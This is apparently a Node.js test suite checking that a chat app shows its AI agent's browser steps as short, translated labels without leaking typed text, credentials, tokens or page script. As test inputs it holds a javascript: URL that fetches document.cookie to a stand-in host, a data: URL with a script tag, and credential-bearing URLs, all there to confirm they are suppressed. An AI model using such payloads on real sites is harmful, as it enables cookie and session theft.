import '../helpers/network-guard.mjs'
import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'

import { initializeRendererI18n } from '../../src/renderer/i18n/init.mjs'
import { resolveBrowserActionLabelParts } from '../../src/renderer/components/chat/browser-action-labels.mjs'
import { formatToolClusterSummary } from '../../src/renderer/components/chat/live-execution-stream-clusters.mjs'
import { resolveExecutionToolLabelParts } from '../../src/renderer/components/chat/live-execution-stream-labels.mjs'
import { buildExecutionStreamItems } from '../../src/renderer/components/chat/live-execution-stream-items.mjs'
import { reduceCanonicalExecutionEvent } from '../../src/renderer/store/chat/live-execution-canonical-reducer.mjs'

const label = (args, state = 'succeeded', result = '') => resolveBrowserActionLabelParts({ toolInput: args, state, result })?.label

test('a browser step is named by its action and target', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  assert.equal(label({ action: 'screenshot', selector: '#hero' }), 'Took screenshot')
  assert.equal(label({ action: 'screenshot' }), 'Took screenshot')
  assert.equal(label({ action: 'screenshot', selector: 'body' }, 'failed'), 'Screenshot failed', 'the root selector is not a target')
  assert.equal(label({ action: 'inspect' }), 'Inspected page')
  assert.equal(label({ action: 'navigate', url: 'https://www.addom.app/docs?x=1' }), 'Opened addom.app')
  assert.equal(label({ action: 'navigate', url: 'http://localhost:5173/' }), 'Opened localhost:5173')
  assert.equal(label({ action: 'navigate', url: 'file:///C:/work/mockups/home.html' }), 'Opened home.html')
  assert.equal(label({ action: 'open_file', path: 'mockups/home.html' }), 'Opened home.html')
  assert.equal(label({ action: 'click', selector: 'button[type=submit]' }), 'Clicked on the page')
  assert.equal(label({ action: 'type', selector: '#email', text: 'someone@example.com' }), 'Typed in a field')
  assert.equal(label({ action: 'find_elements', query: 'Sign in' }), 'Looked for Sign in')
  assert.equal(label({ action: 'find_elements', mode: 'text', query_preview: 'Add document' }), 'Looked for Add document')
  assert.equal(label({ action: 'find_elements', query: 'input[type="file"]' }), 'Looked for elements on the page')
  assert.equal(label({ action: 'read_text' }), 'Read page text')
  assert.equal(label({ action: 'upload_file', path: 'plans/site plan.pdf', selector: '#file' }), 'Attached site plan.pdf')
  assert.equal(label({ action: 'upload_file', path: 'plans/site plan.pdf' }, 'failed'), 'Failed to attach site plan.pdf')
  assert.equal(label({ action: 'find_elements', mode: 'selector', query: '#login' }), 'Looked for elements on the page')
  assert.equal(label({ action: 'navigate', url: 'example.com/reset?token=SECRET123' }), 'Opened example.com')
  assert.equal(label({ action: 'set_viewport', preset: 'phone' }), 'Set page size phone')
  assert.equal(label({ action: 'set_viewport', width: 800, height: 600 }), 'Set page size 800×600')
  assert.equal(label({ action: 'switch_tab', tab: 2 }), 'Worked with tabs')
})

test('the label follows the step state and never carries typed text or page script', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  assert.equal(label({ action: 'click', selector: '#go' }, 'active'), 'Clicking on the page')
  assert.equal(label({ action: 'click', selector: '#go' }, 'failed'), 'Click failed')
  assert.equal(label({ action: 'screenshot' }, 'running'), 'Taking screenshot')
  assert.equal(label({ action: 'execute_js', code: 'document.cookie' }), 'Ran page script')
  assert.doesNotMatch(String(label({ action: 'type', selector: '#pw', text: 'hunter2' })), /hunter2/)
  // Stopped steps keep the shared stopped wording.
  assert.equal(label({ action: 'click', selector: '#go' }, 'cancelled'), undefined)
  assert.equal(label({ action: 'click', selector: '#go' }, 'interrupted'), undefined)
})

test('an address shows only its host or file name, never credentials, paths, tokens or script', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  assert.equal(label({ action: 'navigate', url: 'https://u:p@host.com/x?t=1' }), 'Opened host.com')
  assert.equal(label({ action: 'navigate', url: 'file:///C:/work/50%25%zz.html' }), 'Opened 50%25%zz.html')
  for (const url of ['user:pa55@intranet.local/admin?token=abc', "javascript:fetch('//x?c='+document.cookie)", 'data:text/html,<script>alert(1)</script>']) {
    for (const state of ['succeeded', 'failed']) {
      assert.equal(resolveBrowserActionLabelParts({ toolInput: { action: 'navigate', url }, state }), null, `${url} ${state}`)
    }
  }
})

test('a step on a named element shows the name the page gives it, never the selector', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  assert.equal(label({ action: 'click', selector: '[data-print]' }, 'succeeded', 'Target tab 1.\nClicked button "Print \\"A4\\" page"\nPage now: x | y'), 'Clicked Print "A4" page')
  assert.equal(label({ action: 'type', selector: '#email', text: 'someone@example.com' }, 'succeeded', 'Typed 19 characters into textbox "Email"'), 'Typed in Email')
  assert.equal(label({ action: 'select_option', selector: '#pick', value: 'm45' }, 'succeeded', 'Target tab 1.\nSelected option with value "m45" in combobox "Fly to a pick"'), 'Chose from Fly to a pick')
  assert.equal(label({ action: 'select_option', selector: '#pick', value: 'm45' }), 'Chose an option')
  // Only the browser tool's own first line counts, not text further down that a page may have written.
  assert.equal(label({ action: 'click', selector: '#go' }, 'succeeded', 'Clicked element: #go\nClicked button "Pay now"'), 'Clicked on the page')
})

test('a long name is shortened and an arguments wrapper is read', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  const parts = resolveBrowserActionLabelParts({ toolInput: { args: { action: 'click', selector: '#a' } }, state: 'succeeded', result: `Clicked link "${'a'.repeat(80)}"` })
  assert.equal(parts.verb, 'Clicked')
  assert.equal(parts.identity.length, 60)
  assert.ok(parts.identity.endsWith('…'))
})

test('a picture the app named by its time is called what it is', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  const shown = (inputDetail, state = 'succeeded') => resolveExecutionToolLabelParts({ toolKind: 'file_show', state, inputDetail })
  assert.deepEqual(shown('screenshot-1797985717814.png'), { label: 'Showed a screenshot', verb: 'Showed a screenshot', identity: '' })
  assert.equal(shown('print-1797985775492.jpg').label, 'Showed the printed page')
  assert.equal(shown('recording-1797985775492-0a1b2c3d.webm', 'active').label, 'Showing a recording')
  assert.equal(shown('docs/screenshot-home.png').label, 'Showed screenshot-home.png')
})

test('unknown actions and steps that need a target without one keep the generic label', () => {
  for (const toolInput of [null, {}, { action: 'teleport' }, { action: 'launch' }, { action: 'close' }, { action: 'navigate' }, 'click']) {
    assert.equal(resolveBrowserActionLabelParts({ toolInput, state: 'succeeded' }), null, JSON.stringify(toolInput))
  }
  assert.equal(resolveBrowserActionLabelParts({ toolInput: { action: 'toString' }, state: 'succeeded' }), null)
})

function browserTurn(toolInput, { state = 'succeeded', denyReason = '' } = {}) {
  const events = [
    { kind: 'tool_started', turnId: 'turn-b', eventId: 'start', sessionId: 'call-1', toolKind: 'browser', state: 'active', toolInput, emittedAt: 1 },
    { kind: 'tool_result', turnId: 'turn-b', eventId: 'result', sessionId: 'call-1', toolKind: 'browser', state, toolInput, ...(denyReason ? { denyReason } : {}), emittedAt: 2 },
  ]
  const reduced = events.reduce((current, event) => reduceCanonicalExecutionEvent(current, event), { turnsById: {}, turnOrder: [] })
  return buildExecutionStreamItems(reduced.turnsById['turn-b'], { reasoning: true, commentary: true, tools: true })
}

test('the stream row shows the action as the verb and the target as the dim identity', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  const [shot] = browserTurn({ action: 'screenshot', selector: '#hero' })
  assert.equal(shot.toolKind, 'browser')
  assert.equal(shot.label, 'Took screenshot')
  assert.equal(shot.identity, '')
  assert.equal(shot.evidenceSections[0].value, '#hero', 'the selector stays in the details')
  const [page] = browserTurn({ action: 'inspect' })
  assert.equal(page.label, 'Inspected page')
  assert.equal(page.identity, '')
  const [open] = browserTurn({ action: 'navigate', url: 'https://addom.app/pricing' })
  assert.equal(open.label, 'Opened addom.app')
  // The full address stays in the expanded details.
  assert.equal(open.fullIdentity, 'https://addom.app/pricing')
  const [unknown] = browserTurn({ action: 'launch' })
  assert.equal(unknown.label, 'Used browser')
})

test('a denied browser step keeps the shared denial wording', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  const [denied] = browserTurn({ action: 'click', selector: '#buy' }, { state: 'failed', denyReason: 'user_denied' })
  assert.match(denied.label, /^Denied by you/)
  assert.doesNotMatch(denied.label, /Clicked/)
})

test('a single browser step in a group summary keeps its own label, several are counted', async () => {
  await initializeRendererI18n({ uiLocale: 'en' })
  const [shot] = browserTurn({ action: 'screenshot', selector: '#hero' })
  assert.equal(formatToolClusterSummary([shot]), 'Took screenshot')
  assert.equal(formatToolClusterSummary([shot, shot]), 'Used the browser 2 times')
})

test('every shipped locale translates every browser action label', async () => {
  const families = Object.keys(JSON.parse(fs.readFileSync('src/renderer/i18n/locales/en/core.json', 'utf8')).executionStream.toolLabels.browserActions)
  assert.ok(families.length >= 9)
  for (const locale of fs.readdirSync('src/renderer/i18n/locales')) {
    const set = JSON.parse(fs.readFileSync(`src/renderer/i18n/locales/${locale}/core.json`, 'utf8')).executionStream.toolLabels.browserActions
    assert.deepEqual(Object.keys(set), families, locale)
    for (const family of families) {
      for (const state of ['active', 'completed', 'failed']) assert.ok(String(set[family]?.[state] || '').trim(), `${locale} ${family}.${state}`)
    }
    if (locale === 'en' || locale === 'en-XA') continue
    for (const family of families) {
      assert.notEqual(set[family].completed, JSON.parse(fs.readFileSync('src/renderer/i18n/locales/en/core.json', 'utf8')).executionStream.toolLabels.browserActions[family].completed, `${locale} ${family} left in English`)
    }
  }
  await initializeRendererI18n({ uiLocale: 'de' })
  assert.equal(label({ action: 'screenshot', selector: '#hero' }), 'Screenshot erstellt')
  await initializeRendererI18n({ uiLocale: 'en' })
})
